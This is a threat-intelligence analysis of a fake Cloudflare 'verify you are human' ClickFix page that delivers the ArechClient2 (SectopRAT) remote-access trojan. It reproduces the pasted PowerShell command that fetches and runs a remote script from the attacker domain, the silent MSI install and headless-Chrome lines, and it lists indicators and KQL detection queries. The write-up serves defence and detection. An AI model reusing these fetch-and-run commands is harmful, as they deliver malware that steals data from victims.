---
title: "Fake Cloudflare \"Verify You Are Human\" ClickFix Page Delivers ArechClient2 (Published November 28, 2026)"
date: 2026-11-28
tags: [clickfix, arechclient2, sectoprat, rat, stealer, autoit, dll-sideloading, msi, powershell, threat-intel]
---

# Fake Cloudflare "Verify You Are Human" ClickFix Page Delivers ArechClient2 (Published November 28, 2026)

![family](https://img.shields.io/badge/family-ArechClient2%20%2F%20SectopRAT-b91c1c) ![type](https://img.shields.io/badge/type-RAT%20+%20stealer-c2410c) ![lure](https://img.shields.io/badge/lure-ClickFix%20fake%20Cloudflare%20check-6d28d9) ![ANY.RUN](https://img.shields.io/badge/ANY.RUN-malicious-b91c1c) ![published](https://img.shields.io/badge/published-2026--11--28-1f6feb)

> [!IMPORTANT]
> **Key findings**
> - A page on `lambardianviews[.]com` imitates a **Cloudflare "verify you are human"** check, copies a PowerShell command to the clipboard and asks for **Win+R, Ctrl+V, Enter**.
> - The command runs a script that pulls an MSI, which drops a renamed copy of the legitimate **AutoIt3** interpreter (`Pave046.exe`) and a malicious AutoIt script.
> - ANY.RUN identifies the payload as **ArechClient2 (SectopRAT)**. It opens a hidden headless Chrome and connects to `185.121.233[.]13:443`.
> - Persistence: `DepartManager.vbs` and `.bat` in the Startup folder. None of the dropped files is on VirusTotal.

**Contents:** [Summary](#summary) · [Infection chain](#infection-chain) · [Status (November 28, 2026)](#status-november-28-2026) · [Indicators of Compromise](#indicators-of-compromise) · [Detection ideas](#detection-ideas) · [Sources](#sources)

**TL;DR:** A web page on `lambardianviews[.]com` imitates a Cloudflare "verify you are human" check and tells the visitor to press **Win+R, Ctrl+V, Enter**. The page has already copied a PowerShell command to the clipboard; the text shown for it is "Cloudflare security check (Ray ID: …)". Running it downloads and executes a one-line script that pulls an MSI, which drops a renamed copy of the legitimate **AutoIt3** interpreter and runs a malicious AutoIt script. ANY.RUN identifies the final payload as **ArechClient2** (also known as SectopRAT), a remote-access trojan and stealer, which opens a hidden headless Chrome and connects to a hard-coded C2 at `185.121.233[.]13`. The delivery domain and the C2 were both live during the November 27, 2026, run, and none of the dropped files is on VirusTotal.

> [!CAUTION]
> **No real Cloudflare, Google or Windows check ever asks you to press Win+R and paste something.** That is always malware (a "ClickFix" lure).

---

## Summary

| | |
|---|---|
| **Lure** | `lambardianviews[.]com` — page imitating Cloudflare's "Additional verification required" check |
| **Technique** | ClickFix (clipboard → Win+R → PowerShell), MSI drop, AutoIt loader, DLL/payload unpacking |
| **First stage** | `hxxps://lambardianviews[.]com/s` — PowerShell script fetched by `Msxml2.XMLHTTP` and run with `IEX` |
| **Payload download** | `hxxps://lambardianviews[.]com/p1` — 1 MB MSI (`patch.msi`) |
| **Loader** | `Pave046.exe` — legitimate AutoIt3 interpreter (VirusTotal 1/68), renamed, runs `DepartManager.dat` |
| **Payload** | **ArechClient2 / SectopRAT** (ANY.RUN attribution): RAT + stealer |
| **C2** | `185.121.233[.]13:443` (VDSINA, NL) — direct IP, no DNS, VirusTotal 0/92 |
| **Persistence** | `DepartManager.vbs` and `DepartManager.bat` in the Startup folder |
| **Sandbox report** | [ANY.RUN task 6d6b001d](https://app.any.run/tasks/6d6b001d-784b-4c0f-8a36-110238174820) (Windows 10 x64, 2026-11-27, verdict: malicious) |

---

## Infection chain


```mermaid
%%{init: {"flowchart": {"wrappingWidth": 360, "nodeSpacing": 40, "rankSpacing": 35}}}%%
flowchart TB
    subgraph LU["Lure"]
        direction TB
        L1(["<b>lambardianviews[.]com</b><br/>fake Cloudflare #quot;Additional<br/>verification required#quot; page"])
        L2(["<b>Clipboard</b><br/>PowerShell command shown as<br/>#quot;Cloudflare security check (Ray ID)#quot;"])
        L3(["<b>Victim presses</b><br/>Win+R, Ctrl+V, Enter"])
        L1 --> L2 --> L3
    end
    subgraph D["Download and install"]
        direction TB
        D1(["<b>GET lambardianviews[.]com/s</b><br/>first-stage PowerShell, run with IEX"])
        D2(["<b>GET /p1</b><br/>patch.msi, 1 MB"])
        D3(["<b>msiexec /i patch.msi /qn</b><br/>%LOCALAPPDATA%\Rookie_Hover"])
        D1 --> D2 --> D3
    end
    subgraph P["Loader and payload"]
        direction TB
        P1(["<b>Pave046.exe</b><br/>legitimate AutoIt3, VirusTotal 1/68"])
        P2(["<b>DepartManager.dat</b><br/>malicious AutoIt script"])
        P3(["<b>ArechClient2</b><br/>chrome.exe --headless --no-sandbox"])
        P4(["<b>C2 185.121.233[.]13:443</b><br/>direct IP, no DNS"])
        P5(["<b>Startup folder</b><br/>DepartManager.vbs / .bat"])
        P1 -->|runs| P2 --> P3 --> P4
        P2 --> P5
    end
    L3 --> D1
    D3 --> P1
    class L1,L2 lure
    class L3 decoy
    class D1,D2,D3,P2,P3,P4,P5 mal
    class P1 legit
    classDef lure fill:#4c1d95,stroke:#c4b5fd,color:#f5f3ff
    classDef legit fill:#374151,stroke:#9ca3af,color:#f9fafb
    classDef decoy fill:#1e3a8a,stroke:#93c5fd,color:#eff6ff
    classDef mal fill:#7f1d1d,stroke:#fca5a5,color:#fef2f2
    classDef unk fill:#111827,stroke:#6b7280,color:#d1d5db,stroke-dasharray:5 5
```

*Infection chain as recorded in the ANY.RUN run. `Pave046.exe` is the legitimate AutoIt3 interpreter; don't block it by hash. File hashes are in the IOC section. Purple: lure. Grey: legitimate file or service. Blue: what the user sees. Red: malicious activity.*

<details>
<summary>Text version of the chain</summary>

```
lambardianviews[.]com/                      page imitating Cloudflare "verify you are human"
  └─ clipboard: powershell … Msxml2.XMLHTTP GET /s … IEX
       └─ Win+R  →  Ctrl+V  →  Enter        (victim pastes and runs it)
            └─ GET hxxps://lambardianviews[.]com/s        first-stage PowerShell (1 KB)
                 ├─ GET /p1                                payload, 1 MB MSI
                 ├─ %TEMP%\edgeupd.ps1                     dropper script
                 ├─ msiexec /i %TEMP%\patch.msi /qn        silent install
                 │    └─ %LOCALAPPDATA%\Rookie_Hover\
                 │         ├─ Pave046.exe                  renamed AutoIt3 interpreter
                 │         ├─ DepartManager.dat            malicious AutoIt script
                 │         └─ engine.data                  not analyzed
                 │              └─ Pave046.exe DepartManager.dat
                 │                   ├─ chrome.exe --headless --no-sandbox   (ArechClient2)
                 │                   │    └─ C2  185.121.233[.]13:443
                 │                   └─ Startup\DepartManager.vbs / .bat     persistence
                 └─ GET /callback.php                      204 — infection callback
```

</details>

---

### 1. The lure (ClickFix)

`lambardianviews[.]com` serves a page whose title is "Just a moment…", copying Cloudflare's interstitial. It then shows an **"Additional verification required"** panel showing a "Ray ID" (`949b32c259dd18b0`) and step-by-step instructions:

> 1. Press & hold the Windows Key ⊞ + **R**.
> 2. In the verification window, press **Ctrl + V**.
> 3. Press **Enter** on your keyboard to finish.

![ANY.RUN: the fake Cloudflare "Additional verification required" ClickFix page on lambardianviews[.]com](images/lambardianviews-arechclient2/lambardianviews-01-clickfix-lure.jpg)
*Figure 1: The ClickFix lure. The page has already copied a PowerShell command to the clipboard; the "Verification prompt" field shows it as "Cloudflare security check (Ray ID: 949b32c259dd18b0)". Win+R opens the Run box, Ctrl+V pastes the command, Enter runs it.*

ANY.RUN's network threat log flags the page with **"ET MALWARE Observed ClickFix Powershell Delivery Page Inbound"**.

### 2. The clipboard command

What the victim pastes into the Run box is:

```
powershell -wi mi "$x=New-Object -COM Msxml2.XMLHTTP;
  $x.open('GET','hxxps://lambardianviews[.]com/s',0); $x.send();
  .([scriptblock]::Create($x.responseText))"
```

`-wi mi` runs the window minimized. `Msxml2.XMLHTTP` fetches `/s` over HTTP and `[scriptblock]::Create(...)` runs the response straight in memory, so the first stage never touches disk. The run also contains a Base64 `-EncodedCommand` variant that wraps the same line through `cmd /s /c`, used to relaunch it hidden.

### 3. First stage and payload download

The `/s` script (1 KB) downloads the payload from **`/p1`** (1 MB) and writes a dropper, `%TEMP%\edgeupd.ps1`. That script runs:

```
powershell -nop -ep bypass -f %TEMP%\edgeupd.ps1
cmd /c msiexec /i %TEMP%\patch.msi /qn /norestart
```

`/qn /norestart` is a silent install with no window. A final `GET /callback.php` returns **204 No Content** — a beacon telling the server the infection succeeded.

Observed HTTP on `lambardianviews[.]com`:

| Request | Result | By | Role |
|---|---|---|---|
| `GET /` | 301 → 200 (20 KB) | msedge | ClickFix lure page |
| `GET /s` | 200 (1 KB) | powershell | First-stage script |
| `GET /p1` | 200 (1 MB) | powershell | Payload (MSI) |
| `GET /callback.php` | 204 | powershell | Infection callback |

### 4. The loader: renamed AutoIt3

`patch.msi` extracts to `%LOCALAPPDATA%\Rookie_Hover\` and launches:

```
cmd /c start Pave046.exe DepartManager.dat
```

`Pave046.exe` is **not** malware on its own — it is the legitimate **AutoIt3 interpreter**. VirusTotal lists it as `AutoIt v3 Script` (product name AutoIt v3, original name `AutoIt3.exe`), detected by only 1/68. The same file has been seen under many random names (`Forest095.exe`, `SceneUpdate.exe`, `TeachHelper.exe`, `ProgramDataRuntimePilotSettle079.exe`), so **the filename is a weak indicator** — the campaign renames the interpreter each time.

The malicious logic is in **`DepartManager.dat`**, the AutoIt script passed to it, which is not on VirusTotal. `engine.data` (also unknown to VirusTotal) was not analyzed. The MSI also drops developer files (Visual Studio DLLs, MinGW tools such as `llvm-nm.exe`).

### 5. The payload: ArechClient2 (SectopRAT)

ANY.RUN attributes the payload to **ArechClient2 / SectopRAT** (tracker tags: `arechclient2`, `rat`, `backdoor`, `stealer`), based on a YARA match in `Pave046.exe`'s memory. We did not independently reverse the payload.

A hallmark of ArechClient2 is seen here: `Pave046.exe` starts a **hidden headless Chrome**:

```
chrome.exe --headless --no-sandbox --disable-gpu --mute-audio
           --user-data-dir %TEMP%\vamaavdz.rgk
```

ArechClient2 drives this invisible browser to read cookies and session data and to carry out actions the victim cannot see. The sandbox did not capture a specific stolen-data file in this run — ANY.RUN's "Browser Data 1" entry is the visit to the lure page, not exfiltrated credentials.

### 6. Command and control

`Pave046.exe` connects directly to **`185.121.233[.]13:443`** with no DNS lookup — the C2 IP is hard-coded in the payload.

| Indicator | Detail |
|---|---|
| C2 | `185.121.233[.]13:443` (also 8080, 8787 open) |
| Host | VDSINA (Netherlands), `v942810.hosted-by-vdsina[.]com` |
| VirusTotal | **0/92**, one communicating file |

### 7. Persistence

The payload writes `DepartManager.vbs` and `DepartManager.bat` into the **Startup folder**
(`%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\`), which relaunch `Pave046.exe` at every logon.

---

## Status (November 28, 2026)

| Component | Status |
|---|---|
| `lambardianviews[.]com` | **Live**, resolves to 5.181.156[.]138 (MivoCloud, Moldova) |
| First-stage / payload URLs (`/s`, `/p1`) | Served during the run |
| C2 `185.121.233[.]13` | **Live** (VDSINA) |

The domain was registered on **November 6, 2026** (NiceNIC, Cloudflare nameservers STAN/TIA) and points straight at a MivoCloud server rather than through Cloudflare's proxy.

---

## Indicators of Compromise

### Network

| Indicator | Role |
|---|---|
| `lambardianviews[.]com` | ClickFix lure domain |
| `hxxps://lambardianviews[.]com/s` | First-stage PowerShell script |
| `hxxps://lambardianviews[.]com/p1` | Payload (MSI) download |
| `hxxps://lambardianviews[.]com/callback.php` | Infection callback (204) |
| `5.181.156[.]138` | Delivery server (MivoCloud, MD) |
| `185.121.233[.]13:443` | ArechClient2 C2 (VDSINA, NL) |

### Files

| File | Hash | Verdict |
|---|---|---|
| `patch.msi` (1 MB) | SHA-256 `89c28e7059e25d1e8cf5789d037f02e30da682ad7e7827482205353be39d2917` | Malicious (dropper); not on VirusTotal |
| `cab1.cab` | SHA-256 `9f14eaca921a75e44daeab2dcf7b9c3c82b3f2a20e66424b5c6992c6960ef75f` | MSI cabinet; not on VirusTotal |
| `DepartManager.dat` (28 KB) | MD5 `39593e5f17f12e398b39d768c374c277` | **Malicious** AutoIt script; not on VirusTotal |
| `engine.data` (452 KB) | MD5 `470d24b15aad15579430abcf3569a9e7` | Dropped with the script; not analyzed; not on VirusTotal |
| `Pave046.exe` (1 MB) | SHA-256 `5d69a932a077fee044b193c28e84564143f5c7e51079ab48e88fef74ab0b77b7`<br>MD5 `80cdd5f19d704a001589976bae277bab` | **Legitimate** AutoIt3 interpreter; abused as loader. Do not block by hash alone |

### Host

- `powershell.exe` launched by `explorer.exe` (Run box) with `Msxml2.XMLHTTP` + `IEX`
- `%TEMP%\edgeupd.ps1`, `%TEMP%\patch.msi`
- `%LOCALAPPDATA%\Rookie_Hover\Pave046.exe` (AutoIt3) running `DepartManager.dat`
- `chrome.exe --headless --no-sandbox` with a `%TEMP%` user-data-dir
- `DepartManager.vbs` / `DepartManager.bat` in the Startup folder

---

## Detection ideas

<details>
<summary><b>ClickFix: PowerShell with a COM XMLHTTP download + IEX (KQL)</b></summary>

```kql
DeviceProcessEvents
| where Timestamp > ago(14d)
| where FileName in~ ("powershell.exe", "pwsh.exe")
| where ProcessCommandLine has "Msxml2.XMLHTTP"
     or (ProcessCommandLine has "scriptblock" and ProcessCommandLine has "responseText")
| where InitiatingProcessFileName in~ ("explorer.exe", "cmd.exe")
| project Timestamp, DeviceName, InitiatingProcessFileName, ProcessCommandLine
```

</details>

<details>
<summary><b>AutoIt3 running from a per-campaign folder in LocalAppData</b></summary>

```kql
DeviceProcessEvents
| where Timestamp > ago(14d)
| where ProcessVersionInfoProductName has "AutoIt" or ProcessVersionInfoOriginalFileName =~ "AutoIt3.exe"
| where FolderPath startswith @"C:\Users\" and FolderPath has @"\AppData\Local\"
| where FolderPath !has @"\Program Files"
| project Timestamp, DeviceName, FileName, FolderPath, ProcessCommandLine
```

</details>

<details>
<summary><b>msiexec silent-installing an MSI from the Temp folder</b></summary>

```kql
DeviceProcessEvents
| where Timestamp > ago(14d)
| where FileName =~ "msiexec.exe"
| where ProcessCommandLine has_all ("/i", "/qn") and ProcessCommandLine has @"\AppData\Local\Temp\"
| project Timestamp, DeviceName, ProcessCommandLine, InitiatingProcessFileName
```

</details>

<details>
<summary><b>Headless Chrome with a Temp user-data-dir (ArechClient2 hidden browser)</b></summary>

```kql
DeviceProcessEvents
| where Timestamp > ago(14d)
| where FileName =~ "chrome.exe"
| where ProcessCommandLine has "--headless" and ProcessCommandLine has "--no-sandbox"
| where ProcessCommandLine has @"\AppData\Local\Temp\"
| where InitiatingProcessFileName !in~ ("chrome.exe", "msedge.exe", "explorer.exe")
| project Timestamp, DeviceName, InitiatingProcessFileName, ProcessCommandLine
```

</details>

<details>
<summary><b>Startup-folder persistence (.vbs/.bat)</b></summary>

```kql
DeviceFileEvents
| where Timestamp > ago(14d)
| where ActionType == "FileCreated"
| where FolderPath has @"\Start Menu\Programs\Startup\"
| where FileName endswith ".vbs" or FileName endswith ".bat"
| project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName
```

</details>

<details>
<summary><b>DNS and web proxy</b></summary>

Alert on and block `lambardianviews[.]com`. Alert on any direct connection to `185.121.233[.]13`.

</details>

---

## Sources

Credit to the public platforms whose data this write-up relies on:

- **ANY.RUN**: sandbox run of the lambardianviews ClickFix page and the ArechClient2 chain  
  https://app.any.run/tasks/6d6b001d-784b-4c0f-8a36-110238174820
- **VirusTotal**: `Pave046.exe` (legitimate AutoIt3 interpreter), 1/68 at publication (1/69 on December 2)  
  https://www.virustotal.com/gui/file/5d69a932a077fee044b193c28e84564143f5c7e51079ab48e88fef74ab0b77b7
- **VirusTotal**: C2 IP address, 0/92  
  https://www.virustotal.com/gui/ip-address/185.121.233.13
